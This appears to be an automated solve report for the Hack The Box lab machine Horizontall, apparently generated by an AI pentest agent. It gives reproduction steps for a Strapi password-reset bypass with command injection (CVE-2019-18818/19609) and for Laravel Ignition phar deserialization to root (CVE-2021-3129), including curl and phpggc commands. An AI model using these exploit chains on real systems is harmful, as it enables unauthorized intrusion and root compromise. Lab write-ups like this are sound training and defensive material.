# Horizontall (HTB machine 374)

- **Difficulty** 39 (Easy), Linux
- **Started** 2026-11-27T01:20:45Z, IP `10.129.138.22`
- **ArTeX task** 85
- **User flag** `3f19592600f7a67ba84946e66ce612f0` — accepted
- **Root flag** `5cc88f3fad02359f5aa333aac1fab657` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 129 blobs referencing `10.129.138.22`.
- ArTeX task `85`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Strapi 3.0.0-beta.17.4 at api-prod.horizontall.htb: unauthenticated admin password reset (CVE-2019-18818) yields an admin JWT, then command injection in … (finding #166, `RCE (unauthenticated admin password reset + command injection)`)
  - **critical** — Laravel app on 127.0.0.1:8000 (PHP 7.4.22, facade/ignition, APP_DEBUG on) is vulnerable to CVE-2021-3129: an unauthenticated file-write via … (finding #167, `RCE (Laravel Ignition, CVE-2021-3129)`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.138.22 (HTB "Horizontall", Linux, kernel 4.15.0-154-generic evidenced in / listing). (finding #166)
- Interface: nginx 1.14.0 (Ubuntu) vhost api-prod.horizontall.htb (Strapi on 127.0.0.1:1337, proxied over port 80). (finding #166)
- Endpoints: (finding #166)
- GET /admin/init — unauthenticated version disclosure (strapiVersion: "3.0.0-beta.17.4"). (finding #166)
- POST /admin/auth/reset-password — unauthenticated auth bypass (operator object accepted in code). (finding #166)
- POST /admin/plugins/install — authenticated (Authorization: <redacted> <admin JWT>) command injection via the plugin field. (finding #166)
- Product/version: Strapi 3.0.0-beta.17.4 (fixed upstream in 3.0.0-beta.18); any deployment of this exact build with the admin plugin enabled is affected. (finding #166)
- Asset: HTB Horizontall, 10.129.138.22 — Laravel app on 127.0.0.1:8000 (reachable only from the host; 0.0.0.0:80 serves Strapi at api-prod.horizontall.htb). (finding #167)
- Endpoint / parameter: POST /_ignition/execute-solution, body {"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"variableName":"variable","viewFile":"<path or php://filter chain>"}}. (finding #167)
- App details observed: X-Powered-By: PHP/7.4.22, app root /home/developer/myproject, vulnerable file vendor/facade/ignition/src/Solutions/MakeViewVariableOptionalSolution.php, log path /home/developer/myproject/storage/logs/laravel.log. /_ignition/health-check returns … (finding #167)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #166 (critical, `RCE (unauthenticated admin password reset + command injection)`) — Strapi 3.0.0-beta.17.4 at api-prod.horizontall.htb: unauthenticated admin password reset (CVE-2019-18818) yields an admin JWT, then command injection in /admin/plugins/install …**
- **Attack path:** The Strapi CMS instance exposed at http://api-prod.horizontall.htb (10.129.138.22) runs version 3.0.0-beta.17.4 and accepts a MongoDB operator object in the code field of POST /admin/auth/reset-password, which resets the admin account password without knowing the reset token and returns a valid admin JWT. With that JWT, the plugin installer POST /admin/plugins/install passes the attacker-supplied plugin name to a shell (strapi "install" "<plugin>"), so $(...) command substitution executes arbitrary OS commands as the strapi user — confirmed by reading /home/developer/user.txt (user flag <hex omitted>).
- **Reproduction / commands:** (1) Confirm the vulnerable version (step 39309; vhost was found by reading http://api-prod.horizontall.htb/reviews referenced in the frontend JS bundle, step 39325): curl -s $R $U/admin/init # -> … (2) Bypass the admin password reset by sending a MongoDB operator instead of the numeric code (step 39359): curl -s $R -X POST $U/admin/auth/reset-password \ # -> 200 {"jwt":"<jwt omitted>","user":{"id":3,"username":"admin","email":"admin@horizontall.htb","blocked":null}} … (3) Inject an OS command through the plugin installer (step 39401), writing output into the Strapi web root: JWT='<jwt omitted>' # from step 2 curl -s $R -X POST $U/admin/plugins/install \ # -> 400 {"statusCode":400,...,"id":"An error occurred"} (npm run fails, but $(...) … (4) Read the user flag (steps 39405, 39508): curl -s $R -X POST $U/admin/plugins/install \ curl -s $R $U/r.txt # -> <hex omitted> # uid=1001(strapi) gid=1001(strapi) groups=1001(strapi)

**Finding #167 (critical, `RCE (Laravel Ignition, CVE-2021-3129)`) — Laravel app on 127.0.0.1:8000 (PHP 7.4.22, facade/ignition, APP_DEBUG on) is vulnerable to CVE-2021-3129: an unauthenticated file-write via …**
- **Attack path:** The Laravel application listening on 127.0.0.1:8000 of HTB *Horizontall* (10.129.138.22) exposes the facade/ignition debug endpoint with APP_DEBUG enabled and PHP 7.4.22. The MakeViewVariableOptionalSolution solution in /_ignition/execute-solution performs an unvalidated file_get_contents() on an attacker-supplied viewFile path, which allows an unauthenticated attacker to write arbitrary bytes into storage/logs/laravel.log; a phar:// wrapper on that log then deserializes an attacker-supplied phpggc laravel/rce2 gadget chain and executes arbitrary OS commands as root (uid=0) — CVE-2021-3129.
- **Reproduction / commands:** (1) Foothold/shell on the host. Use the Strapi RCE (CVE-2019-18818 + CVE-2019-19609, see finding #166) to run commands as strapi on 10.129.138.22 — needed because 127.0.0.1:8000 is loopback-only. Confirm the Ignition endpoint from that shell: curl -s -i … (2) Confirm the vulnerable code path by sending a bogus viewFile and reading the debug page: (3) Build the phar gadget on the attacker side (phpggc + PHP CLI): CMD='cat /root/root.txt > /opt/strapi/myapi/public/rootflag.txt; id > /opt/strapi/myapi/public/rootid.txt' php -dphar.readonly=0 phpggc-master/phpggc laravel/rce2 system "$CMD" --phar phar -o c2.phar … (4) Encode the phar for log poisoning (base64, each char followed by =00, prefixed with 16 A padding and suffixed with one A, as in the public CVE-2021-3129 exploit): enc = base64.b64encode(open("c2.phar","rb").read()).decode().rstrip("=") enc = "".join(c + "=00" for c in …

### Privilege escalation

- **Finding #166 (critical) — Strapi 3.0.0-beta.17.4 at api-prod.horizontall.htb: unauthenticated admin password reset (CVE-2019-18818) yields an admin JWT, then command injection …:** The Strapi CMS instance exposed at http://api-prod.horizontall.htb (10.129.138.22) runs version 3.0.0-beta.17.4 and accepts a MongoDB operator object in the code field of POST /admin/auth/reset-password, which resets the admin account password without knowing the reset token and returns a valid admin JWT. With that JWT, the plugin installer POST /admin/plugins/install passes the attacker-supplied plugin name to a shell (strapi "install" "<plugin>"), so $(...) command …
- **Finding #167 (critical) — Laravel app on 127.0.0.1:8000 (PHP 7.4.22, facade/ignition, APP_DEBUG on) is vulnerable to CVE-2021-3129: an unauthenticated file-write via …:** The Laravel application listening on 127.0.0.1:8000 of HTB *Horizontall* (10.129.138.22) exposes the facade/ignition debug endpoint with APP_DEBUG enabled and PHP 7.4.22. The MakeViewVariableOptionalSolution solution in /_ignition/execute-solution performs an unvalidated file_get_contents() on an attacker-supplied viewFile path, which allows an unauthenticated attacker to write arbitrary bytes into storage/logs/laravel.log; a phar:// wrapper on that log then deserializes an …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 374).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=85` has status `done`, completed `2026-11-27T01:35:51.77166+00:00`.
- Findings recorded for this task: 2 (finding IDs #166, #167).
- Measured impact recorded in finding reports: #166: Auth bypass breadth: 3 of 3 MongoDB-operator payloads in code succeeded ({"$gt":0}, {}, {"$ne":null} → HTTP 200 + admin JWT, user.id=3), while 4 of 4 ordinary values (omitted/0/123456/reset-password) were rejected with HTTP 400 Auth.form.error.code.provide — 3/7 total variants … | #167: Command execution proved at uid 0: uid=0(root) gid=0(root) groups=0(root) (from rootid.txt, retrieved over http://api-prod.horizontall.htb/rootid.txt). Sensitive data extracted: /root/root.txt = <hex omitted> (root flag), read through the RCE and exfiltrated into the Strapi …

### Source references

- Queue entry: `notes/queue.json` (id 374, slug `horizontall-374`, state `solved`, retired `true`).
- Task record: `data/tasks/85/` (431 files; task name `HTB Horizontall (10.129.138.22)`).
- Local ARTEX task DB findings: #166, #167.
- Captured transcripts: `data/transcripts/conv-167.jsonl`, `data/transcripts/conv-168.jsonl`, `data/transcripts/exp85-planner.jsonl`, `data/transcripts/exp85-worker-i1106.jsonl`, `data/transcripts/exp85-worker-i1112.jsonl`, `data/transcripts/exp85-worker-i1116.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 129 blobs referencing `10.129.138.22`.
- Historical ARTEX run log: `.work/logs/box-374.log` (main checkout).
